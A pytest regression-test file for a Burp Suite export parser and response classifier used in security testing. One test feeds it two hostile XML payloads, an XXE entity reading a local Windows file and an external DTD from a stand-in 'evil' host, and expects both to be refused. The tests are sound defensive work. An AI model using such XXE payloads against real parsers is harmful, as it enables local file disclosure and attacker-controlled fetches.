#!/usr/bin/env python3
"""
Regression tests for burp/history.py — getting evidence out of Burp without getting lied to.

Run:  .venv/Scripts/python.exe -m pytest tests/test_burp_history.py -q

Three things are tested, each of which has already gone wrong somewhere:

  * a Burp export is UNTRUSTED INPUT. It embeds responses captured from the target, so a DTD or an
    entity declaration in one is a finding about the evidence, not a parsing inconvenience.
  * the PROXY's own page is not the target's answer. In the bob-uganda engagement two responses
    were recorded as `status: 200` from the bank over cleartext HTTP with `alteonp: false`, and the
    bytes are `<html><head><title>Burp Suite</title>` - Burp's "Failed to connect" page. That
    reading supported the exact opposite of the truth about the finding it was gathered for, and no
    per-target fingerprint would have caught it, because the proxy's page is not one of the
    target's classes.
  * a response is classified by body and headers, never by status code, and only against THIS
    engagement's fingerprint - and a signature key the classifier cannot evaluate must be reported
    rather than quietly skipped, because a partial match is looser than the fingerprint specifies.
"""
from __future__ import annotations

import base64
import json
import sys
from pathlib import Path

import pytest

ROOT = Path(__file__).resolve().parent.parent
sys.path.insert(0, str(ROOT))

from burp import history as H  # noqa: E402

SLUG = "_histtest"


def _fingerprint(tmp: Path, extra_key: bool = False) -> None:
    import yaml
    app_sig = {"headers_present": ["X-Trace-Id"], "body_contains": ["WELCOME"]}
    deny_sig = {"body_contains": ["Request Rejected"], "headers_absent": ["X-Trace-Id"]}
    if extra_key:
        deny_sig["set_cookie_count"] = 1          # not implemented by the classifier
    spec = {"target": {"host": "t.example"},
            "classes": {
                "EDGE_DENY": {"signatures": deny_sig,
                              "counts_as_application_response": False,
                              "example": {"file": "edge.txt"}},
                "APPLICATION": {"signatures": app_sig,
                                "counts_as_application_response": True,
                                "example": {"file": "app.txt"}}}}
    d = tmp / "work" / SLUG / "revalidation"
    d.mkdir(parents=True, exist_ok=True)
    (d / "response-classes.yml").write_text(yaml.safe_dump(spec), encoding="utf-8")


def _item(n, response, method="GET"):
    return H.Item(index=n, method=method, path=f"/p{n}", response=response)


BURP_ERROR = ("HTTP/1.1 200 OK\r\nContent-Type: text/html\r\n\r\n"
              "<html><head><title>Burp Suite</title></head><body>"
              "<p>Failed to connect to t.example:80</p></body></html>")
REAL_APP = ("HTTP/1.1 200 OK\r\nX-Trace-Id: abc\r\n\r\n<html>WELCOME back</html>")
EDGE = ("HTTP/1.1 200 OK\r\nConnection: close\r\n\r\n"
        "<html>The requested URL was rejected. Request Rejected</html>")


# ------------------------------------------------------------------- proxy answers ---
def test_the_proxys_own_page_is_never_the_targets_answer(tmp_path, monkeypatch):
    monkeypatch.setattr(H, "ROOT", tmp_path)
    _fingerprint(tmp_path)
    items, meta = H.classify([_item(1, BURP_ERROR), _item(2, REAL_APP), _item(3, EDGE)], SLUG)
    assert items[0].response_class == H.PROXY_ERROR
    assert items[0].counts_as_application is False
    assert "proxy's own answer" in items[0].classified_by[0]
    assert meta["proxy_answers"] == 1
    assert "never counted" in meta["proxy_answer_warning"]
    # and it must not have displaced the real classifications
    assert items[1].response_class == "APPLICATION" and items[1].counts_as_application
    assert items[2].response_class == "EDGE_DENY" and not items[2].counts_as_application
    assert meta["application_responses"] == 1


@pytest.mark.parametrize("body,why", [
    ("<title>Burp Suite</title>", "burp title"),
    ("Failed to connect to host:80", "burp body"),
    ("Burp Suite Professional", "burp chrome"),
    ("OWASP ZAP Error", "zap"),
    ("mitmproxy could not connect", "mitmproxy"),
])
def test_every_proxy_signature_is_detected(body, why, tmp_path, monkeypatch):
    monkeypatch.setattr(H, "ROOT", tmp_path)
    _fingerprint(tmp_path)
    resp = f"HTTP/1.1 200 OK\r\nX-Trace-Id: abc\r\n\r\n<html>WELCOME {body}</html>"
    items, meta = H.classify([_item(1, resp)], SLUG)
    # Note the body ALSO matches the APPLICATION signature. The proxy check runs first on purpose:
    # a proxy page that happens to carry a target marker must not be counted as the target.
    assert items[0].response_class == H.PROXY_ERROR, why
    assert meta["application_responses"] == 0


def test_a_clean_run_reports_zero_proxy_answers_rather_than_omitting_the_key(tmp_path, monkeypatch):
    """A missing key and a zero are different, and only one of them is checkable."""
    monkeypatch.setattr(H, "ROOT", tmp_path)
    _fingerprint(tmp_path)
    _items, meta = H.classify([_item(1, REAL_APP)], SLUG)
    assert meta["proxy_answers"] == 0
    assert "proxy_answer_warning" not in meta


# ------------------------------------------------------------------ untrusted XML ---
def _export(tmp_path, body) -> Path:
    p = tmp_path / "items.xml"
    p.write_text(body, encoding="utf-8")
    return p


def _one_item(req="GET / HTTP/1.1\r\nHost: t\r\n\r\n", resp=REAL_APP) -> str:
    b = lambda s: base64.b64encode(s.encode()).decode()      # noqa: E731
    return ("<?xml version=\"1.0\"?>\n<items burpVersion=\"2026.11.3\"><item>"
            "<url>https://t.example/</url><method>GET</method><path>/</path>"
            "<status>200</status><responselength>10</responselength>"
            f"<request base64=\"true\">{b(req)}</request>"
            f"<response base64=\"true\">{b(resp)}</response></item></items>")


@pytest.mark.parametrize("hostile,marker", [
    ('<!DOCTYPE items [<!ENTITY x SYSTEM "file:///c:/windows/win.ini">]>', "ENTITY declaration"),
    ('<!DOCTYPE items SYSTEM "http://evil/e.dtd">', "DOCTYPE declaration"),
])
def test_a_hostile_export_is_refused_and_named_as_a_finding(hostile, marker, tmp_path):
    p = _export(tmp_path, f'<?xml version="1.0"?>\n{hostile}\n<items></items>')
    with pytest.raises(H.ExportRefused) as e:
        H.parse_export(p)
    msg = str(e.value)
    assert marker in msg
    # The wording matters: this is evidence about the evidence, not a tooling failure to route past.
    assert "finding about the evidence" in msg
    assert "Do not 'just allow' it" in msg


def test_a_clean_export_parses_and_decodes_base64_bodies(tmp_path):
    items = H.parse_export(_export(tmp_path, _one_item()))
    assert len(items) == 1
    assert "WELCOME" in items[0].response
    assert items[0].method == "GET"


def test_the_correlation_header_is_lifted_from_the_request(tmp_path):
    req = "GET / HTTP/1.1\r\nHost: t\r\nX-Research-Id: T00042\r\n\r\n"
    items = H.parse_export(_export(tmp_path, _one_item(req=req)))
    assert items[0].research_id == "T00042"


# --------------------------------------------------------- unevaluated signatures ---
def test_a_signature_key_the_classifier_cannot_evaluate_is_reported(tmp_path, monkeypatch):
    """Silently skipping it would make the match looser than the fingerprint specifies."""
    monkeypatch.setattr(H, "ROOT", tmp_path)
    _fingerprint(tmp_path, extra_key=True)
    _items, meta = H.classify([_item(1, EDGE)], SLUG)
    assert "unevaluated_signature_keys" in meta
    assert "set_cookie_count" in meta["unevaluated_signature_keys"]["EDGE_DENY"]
    assert "weaker than the fingerprint specifies" in meta["unevaluated_warning"]


def test_header_equals_works_for_any_header_not_just_isfatal(tmp_path, monkeypatch):
    """The key used to be generic while the header NAME was hardcoded to isFatal."""
    import yaml
    monkeypatch.setattr(H, "ROOT", tmp_path)
    d = tmp_path / "work" / SLUG / "revalidation"
    d.mkdir(parents=True, exist_ok=True)
    (d / "response-classes.yml").write_text(yaml.safe_dump({"classes": {
        "GATEWAY_DENY": {"signatures": {"header_equals": {"X-Akamai-Deny": "1"}},
                         "counts_as_application_response": False,
                         "example": {"file": "e.txt"}},
        "APP": {"signatures": {"header_equals": {"X-Akamai-Deny": "absent"},
                               "body_contains": ["WELCOME"]},
                "counts_as_application_response": True, "example": {"file": "a.txt"}}}}),
        encoding="utf-8")
    denied = "HTTP/1.1 200 OK\r\nX-Akamai-Deny: 1\r\n\r\nnope"
    items, meta = H.classify([_item(1, denied), _item(2, REAL_APP)], SLUG)
    assert items[0].response_class == "GATEWAY_DENY" and not items[0].counts_as_application
    assert items[1].response_class == "APP" and items[1].counts_as_application
    assert not meta.get("unevaluated_signature_keys")


def test_no_fingerprint_means_nothing_may_be_counted(tmp_path, monkeypatch):
    monkeypatch.setattr(H, "ROOT", tmp_path)
    (tmp_path / "work" / SLUG / "revalidation").mkdir(parents=True, exist_ok=True)
    items, meta = H.classify([_item(1, REAL_APP)], SLUG)
    assert meta["fingerprint_present"] is False
    assert "edge-deny control FIRST" in meta["warning"]
    assert items[0].response_class == "UNKNOWN"


def test_a_declared_application_class_with_no_example_blocks_proven_live(tmp_path, monkeypatch):
    """The live bob-uganda condition, as a test rather than a story."""
    import yaml
    monkeypatch.setattr(H, "ROOT", tmp_path)
    d = tmp_path / "work" / SLUG / "revalidation"
    d.mkdir(parents=True, exist_ok=True)
    (d / "response-classes.yml").write_text(yaml.safe_dump({"classes": {
        "APPLICATION": {"signatures": {"body_contains": ["WELCOME"]},
                        "counts_as_application_response": True,
                        "status_of_this_class": "NOT_YET_CAPTURED",
                        "example": {"file": None}}}}), encoding="utf-8")
    _items, meta = H.classify([_item(1, EDGE)], SLUG)
    assert meta["application_classes_never_captured"] == ["APPLICATION"]
    assert meta["proven_live_available"] is False
    assert "PROVEN_LIVE" in meta["proven_live_blocker"]


def test_observing_one_marks_the_fingerprint_stale_rather_than_disagreeing_silently(
        tmp_path, monkeypatch):
    """What actually bit this engagement: the file said never-captured while captures existed."""
    import yaml
    monkeypatch.setattr(H, "ROOT", tmp_path)
    d = tmp_path / "work" / SLUG / "revalidation"
    d.mkdir(parents=True, exist_ok=True)
    (d / "response-classes.yml").write_text(yaml.safe_dump({"classes": {
        "APPLICATION": {"signatures": {"body_contains": ["WELCOME"]},
                        "counts_as_application_response": True,
                        "status_of_this_class": "NOT_YET_CAPTURED",
                        "example": {"file": None}}}}), encoding="utf-8")
    _items, meta = H.classify([_item(1, REAL_APP)], SLUG)
    assert meta["application_responses"] == 1
    assert "fingerprint_stale" in meta
    assert "records no captured example" in meta["fingerprint_stale"]
    assert "a file that is now wrong" in meta["fingerprint_stale"]


if __name__ == "__main__":
    raise SystemExit(pytest.main([__file__, "-q"]))
